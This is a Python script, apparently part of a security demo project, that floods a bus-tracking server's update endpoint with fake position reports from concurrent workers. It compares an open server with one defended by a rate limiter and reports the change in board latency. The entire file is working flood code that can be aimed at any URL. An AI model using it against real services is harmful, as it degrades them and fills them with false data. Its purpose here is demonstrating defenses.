#!/usr/bin/env python3
"""Attack 2 - telemetry flood (unauthenticated outsider).

Fires hundreds of fake position updates per second using asyncio, filling the
board with junk buses and degrading response time.

Against the open server the flood is accepted and the board fills with junk.
Against the defended server the flood is throttled to HTTP 429 by the rate
limiter after only a handful of requests per client window.

    python attacks/flood.py --duration 5 --concurrency 50
"""

from __future__ import annotations

import asyncio
import json
import random
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

import httpx  # noqa: E402

from cybertransit.config import SETTINGS  # noqa: E402


def _fake_payload(i: int) -> bytes:
    return json.dumps(
        {
            "bus_id": f"flood-{i % 500}",
            "lat": round(random.uniform(24.95, 25.10), 6),
            "lon": round(random.uniform(121.45, 121.60), 6),
            "speed_kmh": round(random.uniform(0, 90), 1),
            "status": "in_service",
            "timestamp": None,
        }
    ).encode()


async def _worker(client: httpx.AsyncClient, url: str, stop_at: float, stats: dict) -> None:
    headers = {"content-type": "application/json"}
    while time.monotonic() < stop_at:
        try:
            r = await client.post(url, content=_fake_payload(random.randint(0, 10_000)), headers=headers)
            stats["sent"] += 1
            if r.status_code < 400:
                stats["accepted"] += 1
            elif r.status_code == 429:
                stats["throttled"] += 1
            else:
                stats["rejected"] += 1
        except httpx.HTTPError:
            stats["errors"] += 1


async def run(server: str | None, duration: float, concurrency: int) -> None:
    base = (server or SETTINGS.base_url()).rstrip("/")
    url = f"{base}/update"
    stats = {"sent": 0, "accepted": 0, "throttled": 0, "rejected": 0, "errors": 0}

    # measure baseline board latency before the flood
    async with httpx.AsyncClient(timeout=10.0) as probe:
        t0 = time.monotonic()
        await probe.get(f"{base}/api/board")
        before_ms = (time.monotonic() - t0) * 1000

        print(f"[*] flooding {url} for {duration}s with {concurrency} workers ...")
        stop_at = time.monotonic() + duration
        start = time.monotonic()
        await asyncio.gather(
            *(_worker(probe, url, stop_at, stats) for _ in range(concurrency))
        )
        elapsed = time.monotonic() - start

        t0 = time.monotonic()
        await probe.get(f"{base}/api/board")
        after_ms = (time.monotonic() - t0) * 1000

    rate = stats["sent"] / elapsed if elapsed else 0
    print(f"\n    requests sent : {stats['sent']}  ({rate:,.0f} req/s)")
    print(f"    accepted      : {stats['accepted']}")
    print(f"    throttled 429 : {stats['throttled']}")
    print(f"    rejected      : {stats['rejected']}")
    print(f"    errors        : {stats['errors']}")
    print(f"    board latency : {before_ms:.1f} ms -> {after_ms:.1f} ms")


def main() -> None:
    from _client import base_arg_parser

    p = base_arg_parser(__doc__ or "telemetry flood attack")
    p.add_argument("--duration", type=float, default=5.0)
    p.add_argument("--concurrency", type=int, default=50)
    args = p.parse_args()
    asyncio.run(run(args.server, args.duration, args.concurrency))


if __name__ == "__main__":
    main()
